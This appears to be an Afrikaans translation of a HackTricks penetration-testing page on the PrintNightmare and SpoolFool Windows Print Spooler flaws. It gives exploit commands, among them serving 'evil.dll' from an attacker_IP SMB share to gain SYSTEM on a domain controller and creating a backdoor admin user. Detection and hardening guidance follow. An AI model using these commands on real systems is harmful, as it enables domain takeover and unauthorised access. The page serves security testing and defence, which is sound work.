# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (Windows-drukspoeler RCE/LPE)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare is die gesamentlike naam vir ’n familie kwesbaarhede in die Windows **Print Spooler** -diens wat **willekeurige kode-uitvoering as SYSTEM** moontlik maak en, wanneer die spooler via RPC bereikbaar is, **afgeleë kode-uitvoering (RCE) op domeinbeheerders en lêerbedieners**. Die CVE’s wat die meeste uitgebuit is, is **CVE-2021-1675** (aanvanklik as LPE geklassifiseer) en **CVE-2021-34527** (volledige RCE). Latere probleme soos **CVE-2021-34481 (“Point & Print”)** en **CVE-2022-21999 (“SpoolFool”)** bewys dat die aanvalsvlak steeds lank nie afgesluit is nie.

As jy op soek is na **verifikasie-afdwinging/-aflos** via die spooler eerder as **bestuurdergebaseerde RCE/LPE**, kyk na [hierdie ander bladsy oor misbruik van drukkerafdwinging](printers-spooler-service-abuse.md). Hierdie bladsy fokus op **die laai van drywers / DLL’s as SYSTEM**.

Vir die afsonderlike **vorm-enumerasie-heapoorloop** en die beperking op bereikbaarheid binne die proses wat administrateur- plus `SeDebugPrivilege`-regte vereis, sien [uitvoerlengtes wat deur die oproeper verklaar word en agtertoe-gepakte stringe](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Kwesbare komponente en CVE’s

| Jaar | CVE | Kort naam | Primitief | Notas |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“PrintNightmare #1”|LPE|Reggestel in die Junie 2021 CU, maar omseil deur CVE-2021-34527|
|2021|CVE-2021-34527|“PrintNightmare”|RCE/LPE|`AddPrinterDriverEx` laat geverifieerde gebruikers toe om ’n bestuurder-DLL vanaf ’n afgeleë gedeelde hulpbron te laai; ná Augustus 2021 vereis dit gewoonlik verswakte Point & Print-beleide|
|2021|CVE-2021-34481|“Wys & Druk”|LPE|Bestuurderinstallasie sonder ’n handtekening deur gebruikers wat nie administrateurs is nie|
|2022|CVE-2022-21999|“SpoolFool”|LPE|Arbitrêre gidskepping → DLL-plasing – werk ná die 2021-regstellings|

Almal misbruik een van die **MS-RPRN / MS-PAR RPC-metodes** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) of vertrouensverhoudings binne **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Uitbuitingstegnieke

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Afgeleë kompromittering van domeinbeheerder (CVE-2021-34527)

’n Geverifieerde maar **nie-bevoorregte** domeingebruiker kan willekeurige DLL’s as **NT AUTHORITY\SYSTEM** op ’n afgeleë drukspooler (dikwels die DC) uitvoer deur:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Gewilde PoC’s sluit in **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) en Benjamin Delpy se `misc::printnightmare / lsa::addsid`-modules in **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Plaaslike voorregte-eskalasie (enige ondersteunde Windows, 2021–2024)

Dieselfde API kan **plaaslik** aangeroep word om ’n drywer vanaf `C:\Windows\System32\spool\drivers\x64\3\` te laai en SYSTEM-voorregte te verkry:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Moderne triage op reggestelde gashere

Op ’n volledig bygewerkte gasheer misluk openbare PrintNightmare-PoC’s dikwels omdat Windows nou standaard slegs **administrateurs** toelaat om drukkerdrywers te installeer (`RestrictDriverInstallationToAdministrators=1` sedert 10 Augustus 2021). Voordat jy ’n uitbuiting op ’n teiken probeer, kyk eers of die omgewing daardie veiligheidsverandering vir ouer drukkerontplooiings teruggedraai het:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Die twee interessantste swak waardes is gewoonlik:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Bevestig vanaf Linux vinnig dat die teiken die betrokke druk-RPC-koppelvlakke blootstel voordat jy ’n PoC uitvoer:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Sommige nuwer openbare nutsmiddels bied ook ’n veiliger **kontrole-/lys** -werkvloei voordat jy ’n DLL stuur:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> As jy `RPC_E_ACCESS_DENIED` (`0x8001011b`) as ’n gebruiker met lae voorregte kry, sien jy gewoonlik die verstekinstelling ná 2021 eerder as ’n vervoerfout.

> Op Windows 11 22H2+ en nuwer kliëntweergawes gebruik afstanddrukwerk standaard **RPC oor TCP** , en **RPC oor benoemde pype** (`\PIPE\spoolss`) is gedeaktiveer tensy dit uitdruklik weer geaktiveer word. Sommige ouer PoC’s en laboratoriumnotas neem steeds aan dat die benoemde pyp bereikbaar is.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Misbruik van Package Point & Print op “reggestelde” netwerke

Baie ondernemingsomgewings het ná die oorspronklike regstellings van 2021 **weens beleid kwesbaar gebly** , omdat hulptoonbank- of drukbedienerwerkvloeie steeds vereis het dat nie-administrateurs drywers installeer/bywerk. In die praktyk word die aanvallerspeelboek dan:

- As sekuriteitsaanwysings heeltemal gedeaktiveer is, is **klassieke PrintNightmare met ’n arbitrêre DLL** steeds die kortste pad.
- As `Only use Package Point and Print` geaktiveer is, moet jy gewoonlik eerder oorskakel na ’n **ondertekende pakketbewuste drywer** -roete as om ’n rou DLL neer te sit.<sup>[[3]](#references)</sup>
- Navorsing uit 2024 het getoon dat **`Package Point and Print - Approved servers` nie op sigself ’n harde vertrouensgrens is nie**: as ’n aanvaller naamoplossing vir een goedgekeurde drukbediener kan vervals of kaap, kan slagoffers steeds herlei word na ’n kwaadwillige bediener wat aan die beleidskontroles voldoen.<sup>[[4]](#references)</sup>
- Selfs die kombinasie van UNC-verharding met afgedwonge RPC-oor-SMB kan onbetroubaar wees, omdat moderne kliënte moontlik **terugval na RPC oor TCP**.<sup>[[4]](#references)</sup>

Dit is waarom moderne PrintNightmare-agtige uitbuiting dikwels meer daaroor gaan om **ondernemingdrukkerontplooiingsbeleid te misbruik** as om die oorspronklike PoC van 2021 onveranderd te herhaal.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – om die regstellings van 2021 te omseil

Microsoft se regstellings van 2021 het die laai van afstandbestuurders geblokkeer, maar **het nie die vouertoestemmings verhard nie**. SpoolFool misbruik die `SpoolDirectory`-parameter om ’n arbitrêre vouer onder `C:\Windows\System32\spool\drivers\` te skep, plaas ’n loonvrag-DLL daar en dwing die spooler om dit te laai:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> Die uitbuiting werk op ten volle gelapte Windows 7 → Windows 11 en Server 2012R2 → 2022 voordat die opdaterings van Februarie 2022 geïnstalleer is<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Opsporing en soektogte

* **PrintService-logboeke** – aktiveer die *Microsoft-Windows-PrintService/Operational* -kanaal en let op **Gebeurtenis-ID 316** (bestuurder bygevoeg/bygewerk; bevat gewoonlik die DLL-name) vir sowel suksesvolle as mislukte pogings. Gebruik dit saam met **Gebeurtenis-ID 808/811** om verdagte spoolermodule-/bestuurderlaaifoute op te spoor.
* **Sysmon** – `Event ID 7` (beeld gelaai) of `11/23` (lêer geskryf/geskrap) binne `C:\Windows\System32\spool\drivers\*` wanneer die ouerproses **spoolsv.exe** is.
* **Prosesafstamming** – skep ’n waarskuwing wanneer **spoolsv.exe** `cmd.exe`, `rundll32.exe`, PowerShell of enige onverwagte, ongetekende kinderproses begin.
* **Netwerktelemetrie** – onverwagte SMB-ophalings vanaf `spoolsv.exe` na aandele wat deur aanvallers beheer word, of ongewone drukker-RPC-verkeer vanaf bedieners wat nie as drukkerbedieners behoort op te tree nie, is albei sterk leidrade.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Versagting en verharding

1. **Werk by!** – Pas die jongste kumulatiewe opdatering toe op elke Windows-gasheer waarop die Print Spooler-diens geïnstalleer is.
2. **Deaktiveer die spooler waar dit nie nodig is nie**, veral op domeinbeheerders:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Blokkeer afstandverbindings** terwyl plaaslike drukwerk steeds toegelaat word – Groepbeleid: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Beperk Punt en Druk tot administrateurs** deur die volgende instelling te gebruik:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Gedetailleerde leiding in Microsoft KB5005652<sup>[[1]](#references)</sup>
5. As besigheidsvereistes `RestrictDriverInstallationToAdministrators=0` noodsaak, beskou elke ander drukkerbeleid as **slegs ’n gedeeltelike versagtingsmaatreël**. Verkies ten minste **pakketbewuste drywers**, aktiveer **Gebruik slegs Pakketpunt en -druk**, en beperk **Pakketpunt en -druk – Goedgekeurde bedieners** tot spesifiek aangewese drukkerbedieners binne die woud.<sup>[[3]](#references)</sup>
6. **Moenie die privaatheid van drukker-RPC terugdraai nie** net om stukkende drukkerkoppelings reg te stel. Omgewings wat `RpcAuthnLevelPrivacyEnabled=0` gestel het, maak die verharding ongedaan wat vir **CVE-2021-1678** bygevoeg is, en verdien gewoonlik ekstra ondersoek tydens ’n sekuriteitstoets.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Verwante navorsing/nutsgoed

* [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)-modules
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – standaard-Impacket-implementering met `-check`-, `-list`- en `-delete`-modusse
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – omhulsel met ingeboude SMB-aflewering, ondersteuning vir verskeie teikens en beide `MS-RPRN`- en `MS-PAR`-modusse
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – misbruik deur jou eie kwesbare drukkerdrywer saam te bring via Pakketpunt en -druk
* SpoolFool-uitbuiting en skrywe
* 0patch-mikropleisters vir SpoolFool en ander spooler-foute

As jy **stawing wil afdwing** via die spooler in plaas daarvan om ’n drywer te laai, gaan na [misbruik van die drukspoolerdiens](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft – KB5005652: Bestuur nuwe verstekgedrag vir Point & Print-drywerinstallasie](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – SpoolFool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – ’n Praktiese gids tot PrintNightmare in 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – Die PrintNightmare is nog nie verby nie](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Ontginning van omgekeerde ingenieurswese 11 (volledige navorsings-PDF)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
